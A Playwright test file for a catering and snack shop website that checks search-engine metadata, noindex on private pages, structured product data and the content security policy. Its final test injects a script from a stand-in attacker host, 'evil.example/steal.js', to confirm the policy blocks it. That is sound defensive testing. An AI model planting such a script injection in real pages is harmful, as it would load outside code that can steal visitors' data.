import { expect, test } from "@playwright/test";

/** One run is enough: nothing here depends on the size of the screen. */
test.skip(({ isMobile }) => isMobile, "Same on every screen");

interface Thing {
  "@type": string;
  [key: string]: unknown;
}
const structuredData = (html: string) => [...html.matchAll(/<script type="application\/ld\+json">(.*?)<\/script>/g)].map(([, json]) => JSON.parse(json!) as Thing);
const meta = (html: string, name: string) => new RegExp(`<meta (?:name|property)="${name}" content="([^"]*)"`).exec(html)?.[1];

test("every page in the sitemap can be found and shared", async ({ request }) => {
  const sitemap = await (await request.get("/sitemap.xml")).text();
  const addresses = [...sitemap.matchAll(/<loc>([^<]*)<\/loc>/g)].map(([, address]) => address!);
  expect(addresses.length).toBeGreaterThan(12);
  const titles = new Set<string>();
  for (const address of addresses) {
    const response = await request.get(address);
    expect(response.status(), address).toBe(200);
    const html = await response.text();
    const title = /<title>([^<]*)<\/title>/.exec(html)?.[1] ?? "";
    expect(titles.has(title), `${address} has the title of another page: ${title}`).toBe(false);
    titles.add(title);
    expect(meta(html, "description"), address).toBeTruthy();
    expect(html, address).toContain(`rel="canonical" href="${address.replace(/\/$/, "")}"`);
    expect((await request.get(meta(html, "og:image")!)).status(), address).toBe(200);
    expect(html.match(/<h1/g), address).toHaveLength(1);
    expect(html, address).not.toMatch(/<img(?![^>]* alt=)/);
  }
  expect(sitemap).not.toMatch(/admin|cart|checkout|profile|login|my-/);
});

test("private pages stay out of search results", async ({ request }) => {
  for (const path of ["/cart", "/checkout", "/login", "/profile", "/my-orders", "/my-bookings", "/admin/login", "/admin/dashboard"]) {
    expect(meta(await (await request.get(path)).text(), "robots"), path).toContain("noindex");
  }
});

test("search engines are told about the business, the menus and the snacks", async ({ request }) => {
  const read = async (path: string) => structuredData(await (await request.get(path)).text());
  const [business] = await read("/");
  expect(business).toMatchObject({ "@type": "FoodEstablishment", name: expect.any(String) });
  expect(Object.values(business!)).not.toContain(null);
  const trail = (await read("/catering/bagara-special")).find((thing) => thing["@type"] === "BreadcrumbList");
  expect(trail?.itemListElement).toHaveLength(3);

  const sitemap = await (await request.get("/sitemap.xml")).text();
  const snack = /<loc>[^<]*(\/snacks\/[^<]+)<\/loc>/.exec(sitemap)?.[1];
  test.skip(!snack, "No snack is on sale");
  const things = await read(snack!);
  expect(things.map((thing) => thing["@type"]).sort()).toEqual(["BreadcrumbList", "Product"]);
  const offers = things.find((thing) => thing["@type"] === "Product")!.offers as Thing[];
  for (const offer of offers) expect(offer).toMatchObject({ priceCurrency: "INR", price: expect.stringMatching(/^\d+\.\d\d$/) });
});

test("the site keeps to its own security policy", async ({ page }) => {
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => console.error(`policy: ${event.violatedDirective} ${event.blockedURI}`));
  });
  const violations: string[] = [];
  page.on("console", (message) => message.text().startsWith("policy:") && violations.push(`${page.url()} ${message.text()}`));
  for (const path of ["/", "/catering/book", "/snacks", "/cart", "/login", "/contact", "/admin/login"]) await page.goto(path, { waitUntil: "networkidle" });
  expect(violations).toEqual([]);
});

test("a page runs nothing from other websites, and cannot be framed", async ({ page }) => {
  const response = await page.goto("/");
  const headers = response!.headers();
  expect(headers["x-powered-by"]).toBeUndefined();
  expect(headers["content-security-policy"]).toContain("frame-ancestors 'none'");
  const blocked = page.waitForEvent("console", (message) => message.text().includes("Content Security Policy"));
  await page.evaluate(() => {
    const script = document.createElement("script");
    script.src = "https://evil.example/steal.js";
    document.head.append(script);
  });
  await blocked;
});
